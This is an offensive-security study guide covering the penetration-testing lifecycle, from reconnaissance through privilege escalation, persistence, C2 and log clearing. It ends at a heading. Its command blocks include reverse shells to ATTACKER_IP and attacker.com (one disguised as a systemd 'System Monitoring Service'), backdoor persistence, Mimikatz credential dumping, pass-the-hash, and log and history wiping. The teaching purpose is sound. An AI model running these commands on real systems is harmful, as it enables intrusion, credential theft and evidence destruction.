# 🧨 PART 6 — PENETRATION TESTING, EXPLOITATION, PRIVILEGE ESCALATION & RED TEAMING

---

## SECTION 1: PENETRATION TESTING FUNDAMENTALS

### What Is Penetration Testing?

**Penetration testing** is an authorized simulated attack against a system, network, or application to identify security weaknesses before malicious actors can exploit them.

**Goals of Penetration Testing:**

| Goal | Definition | Purpose |
|------|-----------|---------|
| **Identify Vulnerabilities** | Find security weaknesses | Patch before exploitation |
| **Assess Impact** | Measure potential damage | Understand business risk |
| **Provide Remediation** | Suggest fixes and improvements | Strengthen security posture |
| **Test Detection** | Verify monitoring/alerting works | Validate security tools |
| **Compliance** | Meet regulatory requirements | Pass audits (PCI-DSS, HIPAA) |

---

### What Are the Types of Penetration Tests?

**Penetration tests differ based on the tester's prior knowledge of the target system.**

| Type | Prior Knowledge | Perspective | Best For |
|------|-----------------|------------|----------|
| **Black Box** | ❌ None | External attacker simulation | Real-world attack simulation |
| **Grey Box** | ⚠️ Partial | Insider with limited access | Insider threat testing |
| **White Box** | ✅ Full | Internal security team | Comprehensive audits |

**Key Difference:**
- Black Box: Most realistic; harder to find vulnerabilities; slower
- White Box: Comprehensive; fastest; requires trusted testers
- Grey Box: Balance between realism and efficiency

---

### What Is Red Team vs Blue Team vs Purple Team?

**Security teams play different roles in organizational defense:**

| Team | Role | Focus | Purpose |
|------|------|-------|---------|
| **Red Team** | Attackers (Offense) | Exploit vulnerabilities | Find weaknesses; simulate APTs |
| **Blue Team** | Defenders (Defense) | Detect and respond | Patch; monitor; respond to incidents |
| **Purple Team** | Collaboration | Both offense and defense | Improve detection capabilities |

**Red Team Characteristics:**
- Authorized attackers
- Long-term engagement (weeks/months)
- Covert operations
- Test detection AND response
- Simulates Advanced Persistent Threats (APTs)

**Blue Team Characteristics:**
- Defensive focus
- Patch vulnerabilities
- Monitor for attacks
- Respond to incidents
- Strengthen defenses

**Purple Team Characteristics:**
- Red and Blue collaborate
- Share tactics and findings
- Improve detection
- Validate defense effectiveness

---

### What Is the Penetration Testing Lifecycle?

**The structured approach to authorized security testing.**

| Phase | Definition | Deliverable |
|-------|-----------|-------------|
| **1. Pre-Engagement** | Contract, scope, rules of engagement | Signed agreement; scope document |
| **2. Reconnaissance** | Gather information (passive and active) | Target inventory; network diagram |
| **3. Scanning & Enumeration** | Find open ports and services | Port scan results; service versions |
| **4. Exploitation** | Gain initial access to system | Proof of access; screenshots |
| **5. Post-Exploitation** | Escalate privileges; move laterally | Root access; internal access |
| **6. Persistence** | Maintain access for extended time | Backdoors; remote access |
| **7. Covering Tracks** | Remove evidence of attack | Cleaned logs; timeline |
| **8. Reporting** | Document findings and fixes | Executive summary; technical details |

---

### What Is the Kill Chain Model?

**The Cyber Kill Chain describes adversary attack progression (by Lockheed Martin).**

| Stage | Definition | Attacker Action | Defender Action |
|-------|-----------|-----------------|-----------------|
| **1. Reconnaissance** | Research target | Gather public information | Monitor OSINT activity |
| **2. Weaponization** | Create exploit | Build payload/malware | Analyze threat intelligence |
| **3. Delivery** | Send to target | Email, USB, website | Block suspicious delivery |
| **4. Exploitation** | Trigger vulnerability | Execute code | Patch; monitor execution |
| **5. Installation** | Install backdoor | Deploy malware/RAT | Detect installation |
| **6. Command & Control (C2)** | Establish communication | Create callback channel | Block C2 traffic |
| **7. Actions on Objectives** | Achieve goals | Data theft; destruction | Detect exfiltration; containment |

**Key Insight:** Defenders can interrupt the kill chain at ANY stage.

---

### What Is the MITRE ATT&CK Framework?

**A knowledge base of adversary tactics and techniques based on real-world observations.**

| Component | Definition | Example |
|-----------|-----------|---------|
| **Tactics** | Why (objectives) | Persistence, Privilege Escalation, Defense Evasion |
| **Techniques** | How (methods) | Create Registry Run Key, DLL Injection, Log Deletion |
| **Procedures** | Specific implementations | Malware X uses Registry Run Key at HKLM\Run\Update |
| **Mitigations** | Defense strategies | Restrict registry modifications; audit access |

**Real-World Usage:**
- Map attack findings to techniques
- Identify gaps in defenses
- Share TTPs (Tactics, Techniques, Procedures)
- Build detection rules

---

### What Is the Difference Between Penetration Test and Red Team?

**Both are authorized security testing, but with different goals and timelines.**

| Aspect | Penetration Test | Red Team |
|--------|-----------------|----------|
| **Duration** | Days to weeks | Weeks to months |
| **Knowledge** | Testers may know scope | Operators covert; unknown to some defenders |
| **Goal** | Find vulnerabilities | Test detection and response capabilities |
| **Detection Awareness** | Defenders may know testing is happening | Long-term covert operation |
| **Scope** | Defined, limited scope | Broader scope; test whole organization |
| **Reporting** | Detailed vulnerability report | Attack chain; detection gaps |
| **Engagement Type** | Known to defenders | Simulates real adversaries |

---

## SECTION 2: RECONNAISSANCE & INFORMATION GATHERING

### What Is Reconnaissance?

**Reconnaissance** is the process of gathering information about a target before launching an attack.

**Two Types of Reconnaissance:**

| Type | Detection | Speed | Legality | Example |
|------|-----------|-------|----------|---------|
| **Passive Recon** | ❌ Undetectable | Slow | ✅ Legal | WHOIS lookup; Google Dorking |
| **Active Recon** | ✅ Detectable | Fast | ⚠️ Gray area | Port scan; banner grabbing |

---

### What Are Passive Reconnaissance Techniques?

**Information gathering without directly contacting the target (no logs).**

| Technique | Tool | Purpose | Example |
|-----------|------|---------|---------|
| **WHOIS Lookup** | `whois` | Find domain registration info | Who owns target.com? |
| **DNS Enumeration** | `dnsrecon`, `dnsenum` | Discover DNS records and subdomains | Find all target.com subdomains |
| **Email Harvesting** | `theHarvester` | Collect employee emails | Get target.com staff emails |
| **Search Engines** | Google Dorking | Find exposed files/directories | `site:target.com filetype:pdf` |
| **Internet Device Search** | `Shodan` | Find exposed servers worldwide | Find MongoDB databases |
| **Certificate Transparency** | `crt.sh` | Discover subdomains from SSL certs | All domains ever SSL-certified |
| **Web Archives** | Wayback Machine | Find old web pages | Historical target.com versions |
| **Code Repositories** | GitHub, GitLab | Find leaked credentials/code | Search for "target" on GitHub |
| **Metadata Extraction** | `exiftool`, `metagoofil` | Extract data from files | Camera location from PDF |
| **Social Media** | LinkedIn, Twitter | Identify employees and roles | Target company employees |

**Common OSINT (Open Source Intelligence) Tools:**

```bash
# DNS Enumeration
dnsrecon -d target.com
dnsenum target.com
fierce -dns target.com

# Subdomain Discovery
sublist3r -d target.com
amass enum -d target.com
subfinder -d target.com

# Certificate Transparency
crt.sh/?q=%25.target.com

# Web Archives
waybackmachine target.com

# Code Repository Search
gitrob                          # Find credentials in code
trufflehog https://github.com/target

# Search Engine Dorking
site:target.com filetype:pdf
site:target.com intext:"password"
site:linkedin.com "target company"

# Metadata Extraction
metagoofil -d target.com -t pdf,doc,xls
exiftool document.pdf
```

---

### What Are Active Reconnaissance Techniques?

**Direct interaction with target (may trigger logs).**

| Technique | Tool | Purpose | Detection Risk |
|-----------|------|---------|-----------------|
| **Port Scanning** | `Nmap`, `Masscan` | Find open services | ✅ High |
| **Banner Grabbing** | `Netcat`, `Nmap` | Identify service versions | ✅ High |
| **Ping Sweep** | `Nmap -sn` | Find live hosts | ✅ Medium |
| **Traceroute** | `traceroute` | Map network path | ⚠️ Medium |
| **DNS Zone Transfer** | `nslookup`, `dig` | Dump all DNS records | ⚠️ Low (often fails) |

**Nmap Port Scanning Examples:**

```bash
# Ping sweep (find live hosts)
nmap -sn 192.168.1.0/24

# TCP SYN scan (fast, stealthy)
nmap -sS -p- target

# Full TCP scan
nmap -sT -p- target

# UDP scan
nmap -sU --top-ports 100 target

# Service version detection
nmap -sV -p 22,80,443 target

# OS detection
nmap -O target

# NSE script scanning (vulnerability check)
nmap --script vuln target
nmap --script smb-enum* target

# Aggressive scan
nmap -A -T4 target

# Timing templates (slower = stealthier)
nmap -T0 target    # Paranoid (very slow)
nmap -T3 target    # Normal (default)
nmap -T5 target    # Insane (very fast)

# Output formats
nmap -oA results target     # All formats (xml, txt, grepable)
nmap -oX results.xml target # XML for parsing
```

**Port Scanning Philosophy:**
- Services can run on ANY port (SSH on 443 looks like HTTPS to firewall)
- Always check UDP ports (SNMP, TFTP often expose secrets)
- New services deployed may only run at certain times

**Example - Daily Monitoring:**

```
Monday 9 AM:
22/tcp open ssh
80/tcp open http

Tuesday 9 AM:
22/tcp open ssh
80/tcp open http
8080/tcp open http-proxy     ← NEW! Deployment happened

Tuesday 3 AM:
22/tcp open ssh
80/tcp open http
873/tcp open rsync          ← NEW! Backup only runs at night
```

---

### What Is Subdomain Takeover?

**Taking control of a subdomain when DNS records point to unregistered or available services.**

**How Subdomain Takeover Works:**

```
1. Organization registers subdomain.target.com
2. Points DNS CNAME to cloud service
3. Organization stops using service but forgets to remove DNS
4. Attacker registers the cloud service
5. Attacker now controls subdomain.target.com
6. Can host malware, phishing, intercept credentials
```

**Subdomain Takeover Example:**

```bash
# Find all subdomains
subfinder -d target.com -o subdomains.txt
amass enum -d target.com >> subdomains.txt
cat subdomains.txt | sort -u > all_subdomains.txt

# Check each subdomain for DNS records
# If DNS points to unregistered/available service:
# - Claim the service
# - Control the subdomain
```

**Vulnerable Services:**
- Amazon S3 buckets
- GitHub Pages
- Heroku
- Microsoft Azure
- Any cloud platform

---

### What Is Web Enumeration?

**Gathering information about web applications and exposed files.**

| Tool | Purpose | Output |
|------|---------|--------|
| **GAU** (GetAllUrls) | Fetch known URLs from multiple sources | List of URLs |
| **httpx** | Fast HTTP toolkit; check live hosts | Status codes; titles; technologies |
| **Nikto** | Web server vulnerability scanner | Vulnerabilities found |
| **Dirbuster/Gobuster** | Directory brute-forcing | Hidden directories |
| **FFUF** | Fast web fuzzer | Valid endpoints |
| **WhatWeb** | Identify web technologies | Framework; CMS; versions |

**Web Enumeration Examples:**

```bash
# Get all known URLs
gau example.com | grep -E "\.js$"

# Check if domains are alive
echo "example.com" | httpx -title -tech-detect -status-code

# Directory brute-force
gobuster dir -u http://target -w wordlist.txt

# Web technology detection
whatweb target.com

# Web vulnerability scanning
nikto -h http://target
```

---

## SECTION 3: SCANNING & ENUMERATION

### What Is Enumeration?

**Extracting detailed information from discovered services.**

| Service | Tool | Information Extracted |
|---------|------|----------------------|
| **SMB/NetBIOS** | `enum4linux`, `smbclient` | Shares; users; groups; policies |
| **FTP** | `ftp` client | Anonymous login; file listing |
| **SNMP** | `snmpwalk` | Device info; network configuration |
| **LDAP** | `ldapsearch` | Active Directory users; structure |
| **HTTP/Web** | Browser; `Burp Suite` | Forms; parameters; hidden fields |

**Service Enumeration Examples:**

```bash
# SMB Enumeration
enum4linux -a target
smbclient -L //target
nbtscan 192.168.1.0/24
rpcclient -U "" target

# SNMP Enumeration
snmpwalk -c public -v1 target
onesixtyone -c community.txt target

# LDAP Enumeration
ldapsearch -x -h target -s base

# Web Enumeration
nikto -h http://target
dirb http://target
gobuster dir -u http://target -w wordlist.txt
```

---

### What Is Vulnerability Scanning?

**Automated scanning to identify known vulnerabilities in systems.**

| Tool | Type | Purpose | Cost |
|------|------|---------|------|
| **Nessus** | Commercial | Comprehensive vulnerability scan | 💰 Expensive |
| **OpenVAS** | Open-source | Similar to Nessus; free | ✅ Free |
| **Nikto** | Open-source | Web server focused | ✅ Free |
| **Qualys** | Commercial | Cloud-based scanning | 💰 Expensive |

---

## SECTION 4: EXPLOITATION & GAINING ACCESS

### What Is Exploitation?

**Using a vulnerability to gain unauthorized access to a system.**

| Stage | Goal | Example |
|-------|------|---------|
| **1. Identify Vulnerability** | Find weakness | Buffer overflow in FTP |
| **2. Develop/Find Exploit** | Create code to exploit | Metasploit module |
| **3. Deliver Exploit** | Send to target | Email; website; payload |
| **4. Execute Exploit** | Trigger vulnerability | Run shellcode |
| **5. Gain Access** | Control system | Shell prompt; reverse shell |

---

### What Are Exploitation Frameworks?

**Pre-built tools containing exploits and payload generators.**

| Framework | Purpose | Strength |
|-----------|---------|----------|
| **Metasploit** | Comprehensive exploitation framework | Largest exploit database; many payloads |
| **Searchsploit** | Local exploit database search | Find exploits on your system |
| **Exploit-DB** | Public exploit database | Website version of searchsploit |

**Metasploit Example:**

```bash
# Start Metasploit
msfconsole

# Search for exploit
search MS17-010

# Use exploit
use exploit/windows/smb/ms17_010_eternalblue

# Set target
set RHOSTS 192.168.1.100

# Set payload
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444

# Execute
exploit
```

---

### What Are Payload Types?

**Different ways to deliver code execution.**

| Payload | Behavior | Advantage | Disadvantage |
|---------|----------|-----------|--------------|
| **Reverse Shell** | Target connects back to attacker | Full control; NAT traversal | Attacker must be listening |
| **Bind Shell** | Target opens listening port | No listening required | Firewall may block |
| **Staged** | Downloads second stage | Small initial payload | Multiple network requests |
| **Stageless** | Full payload in one file | Single transfer | Larger file size |

**Reverse Shell Example:**

```bash
# Attacker (listening)
nc -lvnp 4444

# Target (connects back)
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
```

---

### What Is Remote Code Execution (RCE)?

**Executing commands on a remote system without authentication.**

**RCE Vulnerability Examples:**

| Vulnerability | Example | Impact |
|---------------|---------|--------|
| **Web RCE** | PHP code injection | Execute PHP code on server |
| **Command Injection** | `ping $(whoami)` | Execute system commands |
| **XXE (XML External Entity)** | Parse external XML | Read files; SSRF |
| **Deserialization** | Unsafe object deserialization | Execute code during parsing |

---

### What Are Web Application Vulnerabilities?

**Common security flaws in web applications.**

| Vulnerability | Definition | Impact | Example |
|---------------|-----------|--------|---------|
| **SQLi (SQL Injection)** | Inject SQL into queries | Database breach; authentication bypass | `' OR '1'='1` |
| **XSS (Cross-Site Scripting)** | Inject JavaScript into page | Steal cookies; redirect users | `<script>alert('XSS')</script>` |
| **CSRF (Cross-Site Request Forgery)** | Trick user into request | Change password; transfer funds | Hidden form submission |
| **LFI (Local File Inclusion)** | Include local files in response | Read sensitive files | `../../../etc/passwd` |
| **RFI (Remote File Inclusion)** | Include remote files | RCE; malware injection | Include remote shell |
| **SSRF (Server-Side Request Forgery)** | Server makes requests for attacker | Access internal systems | Cloud metadata access |

**SQL Injection Example:**

```sql
-- Login form: SELECT * FROM users WHERE username='admin' AND password='pass'
-- Inject: ' OR '1'='1
-- Result: SELECT * FROM users WHERE username='' OR '1'='1' AND password='...'
-- Bypasses authentication!
```

**Browser Developer Tools (F12) for Web Testing:**

| Tab | Purpose | Security Use |
|-----|---------|--------------|
| **Elements/Inspector** | View/edit HTML and CSS live | Find hidden fields; modify values |
| **Console** | JavaScript execution | Test XSS payloads; view errors |
| **Network** | All HTTP requests/responses | Find API endpoints; steal tokens |
| **Storage** | Cookies; LocalStorage; SessionStorage | Steal session cookies; modify data |
| **Sources** | JavaScript code | Find hardcoded keys; understand logic |
| **Security** | Certificate info; connection details | Verify HTTPS; check certificate chain |

---

## SECTION 5: POST-EXPLOITATION & PRIVILEGE ESCALATION

### What Is Post-Exploitation?

**Activities after gaining initial access to move deeper into the network.**

| Activity | Purpose | Example |
|----------|---------|---------|
| **Privilege Escalation** | Gain higher permissions | User → Administrator |
| **Lateral Movement** | Access other systems | Compromise other servers |
| **Persistence** | Maintain long-term access | Install backdoor |
| **Data Exfiltration** | Steal sensitive data | Download databases |

---

### What Is Linux Privilege Escalation?

**Methods to gain root/elevated permissions on Linux systems.**

**Common Escalation Vectors:**

| Vector | Description | Detection |
|--------|-------------|-----------|
| **SUID Binaries** | Files with setuid bit; run as owner | `find / -perm -4000` |
| **Sudo Misconfiguration** | Sudo allows command without password | `sudo -l` |
| **Weak File Permissions** | Writable system files | `find / -writable` |
| **Cron Jobs** | Scheduled scripts with poor permissions | Check `/etc/crontab` |
| **Kernel Exploits** | OS vulnerabilities (Dirty COW, PwnKit) | Check kernel version |
| **Capabilities** | Special permissions on binaries | `getcap -r /` |

**Linux Enumeration:**

```bash
# System information
uname -a
cat /etc/issue
cat /proc/version
hostnamectl

# User information
id
whoami
sudo -l                          # What can I run as sudo?
cat /etc/passwd
cat /etc/group

# Find SUID binaries
find / -perm -4000 2>/dev/null

# Find capabilities
getcap -r / 2>/dev/null

# Cron jobs
cat /etc/crontab
ls -la /etc/cron*
crontab -l

# Running processes
ps aux
pspy                            # Monitor processes without root

# Network connections
netstat -tulpn
ss -tulpn

# Interesting files
find / -name "*.txt" -o -name "*.conf" 2>/dev/null
```

**SUID Binary Exploitation (GTFOBins):**

```bash
# If 'find' has SUID:
find /etc/passwd -exec /bin/sh \;

# If 'vim' has SUID:
vim -c ':!sh'

# If 'python' has SUID:
python -c 'import os; os.setuid(0); os.system("/bin/sh")'

# If 'less' has SUID:
less /etc/passwd
!bash
```

**Tools:**
- **LinPEAS**: Automated Linux privilege escalation scanner
- **Linux Exploit Suggester**: Find kernel exploits for your version
- **GTFOBins**: Database of SUID binary exploitation techniques

---

### What Is Windows Privilege Escalation?

**Methods to gain SYSTEM/elevated permissions on Windows systems.**

**Common Escalation Vectors:**

| Vector | Description | Detection |
|--------|-------------|-----------|
| **Unquoted Service Paths** | Space in path without quotes; DLL search order | `wmic service list brief` |
| **Weak Service Permissions** | Writable service binary/folder | `accesschk.exe` |
| **AlwaysInstallElevated** | MSI files run as SYSTEM | Check registry |
| **Token Impersonation** | Abuse SeImpersonate privilege | `Juicy Potato` |
| **DLL Hijacking** | Replace/add malicious DLL | Monitor imports |
| **Registry Misconfigs** | Writable HKLM registry | Check permissions |
| **Scheduled Tasks** | Poorly configured automation | `schtasks /query` |
| **Kernel Exploits** | OS vulnerabilities (MS16-032, MS17-010) | Check patches |

**Windows Enumeration:**

```powershell
# System information
systeminfo
whoami /all                     # Show all groups and privileges
whoami /priv                    # Show security privileges
net users
net localgroup administrators

# Find passwords in files
findstr /si password *.txt *.xml *.config
reg query HKLM /f password /t REG_SZ /s

# Check patches
wmic qfe                        # Quick Fix Engineering

# Services
sc query
accesschk.exe -uwcqv "Authenticated Users" *

# Scheduled tasks
schtasks /query /fo LIST /v

# Startup programs
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run

# Network connections
netstat -ano

# Processes and privileges
tasklist /v
Get-Process
```

**Windows Privilege Escalation Examples:**

```batch
# Unquoted Service Path example:
REM Service path: C:\Program Files\My App\service.exe
REM Windows searches: C:\Program.exe, C:\Program Files\My.exe, C:\Program Files\My App\service.exe
REM Place backdoor at C:\Program Files\My.exe and restart service

# AlwaysInstallElevated
msiexec /i backdoor.msi /quiet /norestart

# Token Impersonation
juicypotato.exe -l 1337 -p C:\backdoor.exe -t *
```

**Tools:**
- **WinPEAS**: Automated Windows privilege escalation scanner
- **Seatbelt**: .NET privilege escalation enumeration tool
- **PowerUp**: Hunt for privilege escalation vulnerabilities
- **Windows LOLBins**: Living off the Land Binaries (certutil, mshta, regsvr32, PowerShell)

---

### What Is Token Impersonation?

**Stealing and reusing security tokens to act as another user.**

**Windows Security Tokens:**
- **Access Token**: Identifies user, groups, privileges
- **Holds information** about permissions and capabilities
- **Can be stolen** from running processes
- **SeImpersonate privilege** allows creating new tokens

**Token Impersonation Attack:**

```
1. Attacker gains code execution
2. Steals token from running process (e.g., SYSTEM)
3. Impersonates that user's security context
4. Can execute code as SYSTEM user
5. Full system compromise
```

**Tools:**
- **Juicy Potato**: Exploit SeImpersonate privilege (Windows 7-10)
- **Rotten Potato**: Windows 7/8 token impersonation
- **Mimikatz**: Credential extraction and token manipulation

---

### What Is Credential Dumping?

**Extracting passwords and hashes from memory or system storage.**

**Credential Sources:**

| Source | Tool | Information |
|--------|------|-------------|
| **SAM Database** | `mimikatz`, `hashdump` | Local user password hashes |
| **LSASS Process** | `mimikatz sekurlsa` | Cleartext passwords; session tokens |
| **Disk** | `LaZagne` | Stored credentials (browsers, apps) |
| **Registry** | `reg query` | Cached credentials; service accounts |

**Mimikatz Example:**

```powershell
# Run Mimikatz
mimikatz.exe

# Dump cleartext passwords from LSASS
privilege::debug
sekurlsa::logonpasswords

# Pass-the-hash (use hash without password)
sekurlsa::pth /user:Administrator /domain:WORKGROUP /ntlm:64f12cddaa88057e06a81b54e73b949b
```

**Tools:**
- **Mimikatz**: Windows credential extraction and manipulation
- **LaZagne**: Cross-platform password extraction
- **hashdump**: Extract SAM hashes (Metasploit)

---

### What Is Lateral Movement?

**Moving from one compromised system to another within the network.**

**Lateral Movement Methods:**

| Method | Tool | Example |
|--------|------|---------|
| **Pass-the-Hash (PtH)** | `mimikatz`, `pth-toolkit` | Use hash instead of password |
| **Pass-the-Ticket (PtT)** | `mimikatz` | Reuse stolen Kerberos tickets |
| **PSExec** | `impacket-psexec` | Remote command execution |
| **WMI** | `wmic`, PowerShell WMI | Remote process execution |
| **RDP** | `xfreerdp` | Remote Desktop Protocol access |
| **SSH** | `ssh`, `sshpass` | Secure Shell access |
| **SMB** | `impacket` | Server Message Block exploitation |

**Pass-the-Hash (PtH) Example:**

```bash
# Extract hash from target
mimikatz# sekurlsa::logonpasswords
# Get: NTLM hash of user

# Use hash to authenticate (without knowing password)
pth-winexe -U Administrator%aad3b435b51404eeaad3b435b51404ee:64f12cddaa88057e06a81b54e73b949b //192.168.1.100 cmd
```

**SSH Tunneling (Pivoting):**

```bash
# Local port forward (attacker → target → internal)
ssh -L 3306:internal_db:3306 user@target
# Now: localhost:3306 connects to internal_db:3306 through target

# Remote port forward (target → attacker → internal)
ssh -R 4444:internal_service:4444 user@target

# SOCKS proxy (pivot through target)
ssh -D 1080 user@target
# Configure proxychains to route through 127.0.0.1:1080
```

**Windows PowerShell Remoting:**

```powershell
# Enable remoting (if disabled)
Enable-PSRemoting -Force

# Create session
$cred = Get-Credential
$session = New-PSSession -ComputerName TARGET -Credential $cred

# Execute commands
Invoke-Command -Session $session -ScriptBlock {whoami}
Invoke-Command -ComputerName TARGET -Credential $cred -ScriptBlock {Get-Process}
```

---

### What Is Persistence?

**Maintaining access to a compromised system for extended periods.**

**Linux Persistence Methods:**

| Method | Detection | Stealth |
|--------|-----------|---------|
| **SSH Keys** | Check `~/.ssh/authorized_keys` | ⭐ Good |
| **Cron Jobs** | Check `/etc/crontab` | ⭐ Good |
| **Systemd Services** | Check `/etc/systemd/system` | ⭐⭐ Excellent |
| **Init Scripts** | Check `/etc/init.d` | ⭐ Good |
| **Shell RC files** | Check `.bashrc`, `.bash_profile` | ⭐ Good |

**Linux SSH Key Persistence:**

```bash
# Add SSH public key
mkdir -p ~/.ssh
echo "ssh-rsa AAAA... attacker@kali" >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys

# Now attacker can SSH without password
ssh user@target
```

**Linux Cron Persistence:**

```bash
# User crontab
(crontab -l 2>/dev/null; echo "* * * * * /tmp/backdoor.sh") | crontab -

# System crontab
echo "* * * * * root /tmp/backdoor.sh" >> /etc/crontab

# Cron directory
echo "bash /tmp/backdoor.sh" > /etc/cron.hourly/backup
chmod +x /etc/cron.hourly/backup
```

**Linux Systemd Service Persistence:**

```bash
# Create service file
cat << EOF > /etc/systemd/system/backdoor.service
[Unit]
Description=System Monitoring Service

[Service]
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/attacker.com/4444 0>&1'
Restart=always
RestartSec=60

[Install]
WantedBy=multi-user.target
EOF

# Enable and start
systemctl daemon-reload
systemctl enable backdoor.service
systemctl start backdoor.service
```

**Windows Persistence Methods:**

| Method | Detection | Stealth |
|--------|-----------|---------|
| **Registry Run Keys** | Check registry | ⭐ Good |
| **Startup Folder** | Check `%APPDATA%\Startup` | ⭐ Good |
| **Scheduled Tasks** | Check `schtasks` | ⭐ Good |
| **Services** | Check `sc query` | ⭐ Good |
| **WMI Event Subscription** | Check WMI | ⭐⭐ Excellent |

**Windows Registry Run Key:**

```batch
REM Add to HKCU (survives reboot)
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Backdoor /t REG_SZ /d "C:\Windows\backdoor.exe"

REM Add to HKLM (system-wide)
reg add HKLM\Software\Microsoft\Windows\CurrentVersion\Run /v Backdoor /t REG_SZ /d "C:\Windows\backdoor.exe"
```

**Windows Scheduled Task:**

```powershell
# PowerShell scheduled task
$Action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-WindowStyle Hidden -File C:\Windows\backdoor.ps1"
$Trigger = New-ScheduledTaskTrigger -AtStartup
Register-ScheduledTask -TaskName "SystemUpdate" -Trigger $Trigger -Action $Action -RunLevel Highest

# Or command line
schtasks /create /tn "SystemUpdate" /tr "C:\Windows\backdoor.exe" /sc onlogon /ru System /rl highest
```

**Windows Service Installation:**

```batch
# Create service
sc create Backdoor binPath= "C:\Windows\backdoor.exe" start= auto
sc start Backdoor

# Delete service
sc delete Backdoor
```

---

### What Is Kerberos and Kerberoasting?

**Kerberos is a network authentication protocol used extensively in Windows enterprises.**

**Kerberos Authentication Flow:**

```
1. User enters password
2. KDC (Key Distribution Center) issues TGT (Ticket Granting Ticket)
3. User requests service ticket from TGS (Ticket Granting Service) using TGT
4. User presents service ticket to service
5. Service grants access

KEY: No password sent after initial TGT (unlike other protocols)
```

**Kerberos Attacks:**

| Attack | Target | Impact | Mitigation |
|--------|--------|--------|-----------|
| **Kerberoasting** | Service accounts | Crack password offline | Strong passwords; monitor |
| **Golden Ticket** | krbtgt hash | Domain admin access | Monitor TGT creation |
| **Silver Ticket** | Service hash | Forge service tickets | Monitor ticket generation |
| **Pass-the-Ticket** | Stolen tickets | Lateral movement | Monitor ticket usage |

**Kerberoasting Attack:**

```bash
# Request service tickets
GetUserSPNs.py -request -dc-ip 192.168.1.100 domain.local/user

# Save to file and crack offline with Hashcat
hashcat -m 13100 kerberos_hashes.txt wordlist.txt

# Now you have service account password
```

---

### What Is Data Exfiltration?

**Stealing and removing data from the compromised network.**

**Exfiltration Methods:**

| Method | Detection | Speed | Stealth |
|--------|-----------|-------|---------|
| **HTTP/HTTPS Upload** | ⭐ Easy to detect | ⭐⭐ Fast | ⚠️ Medium |
| **DNS Tunneling** | ⭐⭐ Harder | ⭐ Slow | ⭐⭐ Good |
| **ICMP Tunneling** | ⭐⭐ Harder | ⭐ Slow | ⭐⭐ Good |
| **Cloud Storage** | ⭐⭐ Harder | ⭐⭐ Fast | ⭐⭐ Good |
| **Email** | ⭐ Easy to detect | ⭐⭐ Fast | ⚠️ Medium |
| **Steganography** | ⭐⭐⭐ Very hard | ⭐ Slow | ⭐⭐⭐ Excellent |

**Exfiltration Tools:**

| Tool | Protocol | Use |
|------|----------|-----|
| **iodine** | DNS tunneling | Data over DNS |
| **dnscat2** | DNS tunneling | Interactive C2 over DNS |
| **ptunnel** | ICMP tunneling | Tunnel over ICMP ping |
| **icmpsh** | ICMP tunneling | Interactive shell over ICMP |

---

## SECTION 6: COMMAND & CONTROL (C2)

### What Is Command and Control (C2)?

**Infrastructure that allows attackers to communicate with and control compromised systems remotely.**

**C2 Components:**

| Component | Purpose | Example |
|-----------|---------|---------|
| **C2 Server** | Central control point | Attacker's server |
| **C2 Listener** | Receives connections | HTTP listener on port 80 |
| **Agent/Implant** | Malware on target | Meterpreter; beacon |
| **C2 Communication** | Data transfer | HTTPS; DNS; custom protocol |
| **Command Queue** | Jobs to execute | "Download file X" |

---

### What Are C2 Frameworks?

**Pre-built infrastructure for managing compromised systems.**

| Framework | Language | Strengths | Cost |
|-----------|----------|-----------|------|
| **Cobalt Strike** | Java | Professional; advanced features | 💰💰 $$$$ |
| **Metasploit** | Ruby | Widely used; exploit integration | ✅ Free |
| **Empire** | Python | PowerShell focused; flexible | ✅ Free |
| **Sliver** | Go | Modern; cross-platform | ✅ Free |
| **Covenant** | C# | .NET framework | ✅ Free |
| **Havoc** | C | Modern; fast | ✅ Free |
| **PoshC2** | PowerShell | Windows focused | ✅ Free |

**Real-World C2 Characteristics:**
- Encrypt all communications
- Use legitimate protocols (HTTPS, DNS)
- Multiple communication paths (redundancy)
- Jitter and randomization (avoid detection)
- Can run for months without detection

---

### What Is C2 Evasion?

**Techniques to avoid detection of C2 communications.**

| Technique | Description | Example |
|-----------|-------------|---------|
| **Domain Fronting** | Hide C2 traffic behind CDN | HTTPS to Google/Cloudflare masks real C2 |
| **Jitter** | Random delays between beacons | Beacon every 30-300 seconds (randomized) |
| **Sleep** | Long sleep periods | Agent sleeps 8 hours, then beacons |
| **Protocol Obfuscation** | Hide protocol in legitimate traffic | C2 over HTTPS looks like normal web traffic |
| **DGA (Domain Generation Algorithm)** | Generate domains dynamically | Hard to block with static domains |
| **Encrypted C2** | Encrypt all communications | TLS/SSL encryption |
| **Legitimate Protocols** | Use DNS, HTTPS, ICMP | Hard to block without breaking normal operations |

---

## SECTION 7: COVERING TRACKS & LOG MANIPULATION

### What Is Log Manipulation?

**Deleting or modifying evidence of an attack in system logs.**

**Why Attackers Manipulate Logs:**
- Remove evidence of presence
- Hide attack methodology
- Prevent detection of lateral movement
- Delay incident response

**Windows Event Log Clearing:**

```powershell
# Clear all Windows event logs
wevtutil cl System
wevtutil cl Security
wevtutil cl Application

# Clear specific event
wevtutil qe Security /q:"*[System[(EventID=4624)]]"
```

**Linux Log Manipulation:**

```bash
# Clear auth log
echo > /var/log/auth.log

# Clear command history
history -c
rm ~/.bash_history

# Exit without saving history
kill -9 $$
```

**Sophisticated Log Techniques:**
- Edit logs while maintaining checksums
- Selectively delete specific entries
- Modify log rotation configuration
- Compromise remote syslog servers
- Use log2timeline to hide manipulation

---

### What Is Timestamp Manipulation?

**Changing file creation/modification times to hide malware activity.**

**Windows Timestomping:**

```powershell
# Change all timestamps to January 1, 2020
(Get-Item file.txt).CreationTime = '01/01/2020 12:00:00'
(Get-Item file.txt).LastWriteTime = '01/01/2020 12:00:00'
(Get-Item file.txt).LastAccessTime = '01/01/2020 12:00:00'
```

**Linux Timestomping:**

```bash
# Set specific timestamp
touch -t 202001011200 file.txt

# Copy timestamps from another file
touch -r reference_file target_file

# Create file with past date
touch -d "2020-01-01 12:00:00" file.txt
```

**Detection:**
- Examine file system metadata
- Check event logs and journals
- Look for timestamps in past or future
- Verify NTFS MFT timestamps

---

### What Are Steganography and Data Hiding?

